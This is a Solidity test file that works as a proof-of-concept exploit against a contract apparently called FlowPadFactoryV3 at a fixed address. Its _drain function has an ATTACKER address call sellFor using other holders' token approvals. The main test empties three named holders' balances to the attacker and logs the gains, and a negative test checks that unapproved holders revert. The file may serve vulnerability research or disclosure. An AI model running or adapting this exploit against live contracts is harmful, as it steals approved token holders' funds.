// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

interface Vm {
    function prank(address) external;
    function deal(address, uint256) external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function symbol() external view returns (string memory);
}
interface IFlowPadFactoryV3 {
    function sellFor(address token, uint256 amount, uint256 minOut, uint256 deadline, address from, address to) external;
}

contract SellForFreshTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant FACTORY = 0x7807df63d4f31410aE420fD117b805d43CBe3262;
    address constant ATTACKER = address(0x0000000000000000000000000000000000001234);
    event log_named_uint(string key, uint256 val);

    function _drain(address token, address holder, uint256 amount) internal returns (uint256 gain) {
        require(IERC20(token).allowance(holder, FACTORY) >= amount, "allowance");
        require(IERC20(token).balanceOf(holder) >= amount, "balance");
        uint256 beforeBal = ATTACKER.balance;
        uint256 beforeHolder = IERC20(token).balanceOf(holder);
        vm.prank(ATTACKER);
        IFlowPadFactoryV3(FACTORY).sellFor(token, amount, 0, type(uint256).max, holder, ATTACKER);
        require(beforeHolder - IERC20(token).balanceOf(holder) == amount, "holder delta");
        gain = ATTACKER.balance - beforeBal;
    }

    function test_freshPin_fullDrain() public {
        uint256 beforeFactory = FACTORY.balance;
        uint256 g1 = _drain(0x22D2E5C0e6C8E4524A93Edd1b891829f64B5e7e7, 0x1F380E72C86Cc7E58f60452f215D8C1470b58a55, 145056117751061116870414);
        uint256 g2 = _drain(0x244986726BAf02A944Ef7965d0b937F145fE9B65, 0xB2C523cc890Bec1EbEf807Ffc17ee0C49d5c3fA1, 4817184276454186448639629);
        uint256 g3 = _drain(0x9335390D60Fe3A31413EdAc57bdf7072A2cbf643, 0x583eF05F07d0D28eF7850De08dE0C69Fc7388B70, 82297455126173399222972);
        require(g1 + g2 + g3 == beforeFactory - FACTORY.balance, "conservation");
        emit log_named_uint("gain_1", g1);
        emit log_named_uint("gain_2", g2);
        emit log_named_uint("gain_3", g3);
        emit log_named_uint("total_gain", g1 + g2 + g3);
        emit log_named_uint("factory_before", beforeFactory);
        emit log_named_uint("factory_after", FACTORY.balance);
    }

    function test_negative_unapprovedHolderReverts() public {
        // WETH holder with zero allowance to factory: sellFor must revert (transferFrom allowance)
        address token = 0x0Bd7D308f8E1639FAb988df18A8011f41EAcAD73;
        address from = 0x000000000000000000000000000000000000dEaD;
        uint256 bal = IERC20(token).balanceOf(from);
        require(bal > 0, "need bal");
        vm.prank(ATTACKER);
        (bool ok,) = FACTORY.call(abi.encodeWithSelector(IFlowPadFactoryV3.sellFor.selector, token, bal, 0, type(uint256).max, from, ATTACKER));
        require(!ok, "must revert");
    }
}
